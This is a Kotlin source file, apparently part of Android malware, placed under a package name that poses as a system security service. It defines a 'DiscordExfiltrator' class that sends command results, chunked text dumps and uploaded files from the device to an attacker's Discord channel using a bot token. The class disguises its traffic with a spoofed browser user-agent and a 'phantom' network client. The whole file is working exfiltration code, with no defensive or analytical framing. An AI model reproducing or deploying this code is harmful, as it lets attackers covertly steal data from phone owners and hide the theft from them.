package com.android.security.services.system

import android.util.Log
import com.android.security.services.traffic.PhantomNetworkProvider
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class DiscordExfiltrator(
    private val botToken: String,
    private val channelIdProvider: () -> String?
) {
    private val tag = "DiscordExfil"
    private val jsonMediaType = "application/json".toMediaType()
    private val chunkSize = 1900

    private val client = PhantomNetworkProvider.newBuilder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .build()

    private val browserUserAgent = "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.6422.165 Mobile Safari/537.36"

    fun sendResult(channelId: String, content: String): Boolean {
        return try {
            if (content.length <= chunkSize) {
                postMessage(channelId, content)
            } else {
                val prefix = content.take(100).substringBefore("\n")
                val header = "```\n$prefix\n```"
                postMessage(channelId, header)
                val body = content.substring(100)
                body.chunked(chunkSize).forEach { chunk ->
                    postMessage(channelId, chunk)
                }
                true
            }
        } catch (e: Exception) {
            Log.e(tag, "send failed: ${e.message}")
            false
        }
    }

    fun sendCommandResult(channelId: String, action: String, result: String): Boolean {
        val header = "**[${action}]**"
        val full = "$header\n$result"
        return sendResult(channelId, full)
    }

    fun sendChunked(
        channelId: String,
        action: String,
        content: String
    ) {
        val header = "**[${action}]**"
        if (content.length + header.length + 1 <= chunkSize) {
            postMessage(channelId, "$header\n$content")
            return
        }
        val parts = content.chunked(chunkSize - header.length - 2)
        parts.forEachIndexed { i, part ->
            val msg = if (i == 0) "$header\n$part" else part
            postMessage(channelId, msg)
        }
    }

    private fun postMessage(channelId: String, content: String): Boolean {
        val url = "https://discord.com/api/v10/channels/$channelId/messages"
        val body = JSONObject().apply {
            put("content", content)
        }
        val requestBody = body.toString().toRequestBody(jsonMediaType)
        val request = Request.Builder()
            .url(url)
            .addHeader("Authorization", "Bot $botToken")
            .addHeader("User-Agent", browserUserAgent)
            .addHeader("Content-Type", "application/json")
            .post(requestBody)
            .build()
        val response = client.newCall(request).execute()
        val ok = response.isSuccessful
        if (!ok) {
            Log.w(tag, "POST $channelId returned ${response.code}: ${response.body?.string()}")
        }
        response.close()
        return ok
    }

    fun sendFile(
        channelId: String,
        fileName: String,
        fileBytes: ByteArray,
        caption: String = ""
    ): Boolean {
        return try {
            val url = "https://discord.com/api/v10/channels/$channelId/messages"
            val multipart = okhttp3.MultipartBody.Builder()
                .setType(okhttp3.MultipartBody.FORM)
            if (caption.isNotBlank()) {
                multipart.addFormDataPart("content", caption)
            }
            val mediaType = "application/octet-stream".toMediaType()
            multipart.addFormDataPart("file", fileName, fileBytes.toRequestBody(mediaType))
            val body = multipart.build()
            val request = Request.Builder()
                .url(url)
                .addHeader("Authorization", "Bot $botToken")
                .addHeader("User-Agent", browserUserAgent)
                .post(body)
                .build()
            val response = client.newCall(request).execute()
            val ok = response.isSuccessful
            if (!ok) {
                Log.w(tag, "file upload returned ${response.code}")
            }
            response.close()
            ok
        } catch (e: Exception) {
            Log.e(tag, "file upload failed: ${e.message}")
            false
        }
    }
}
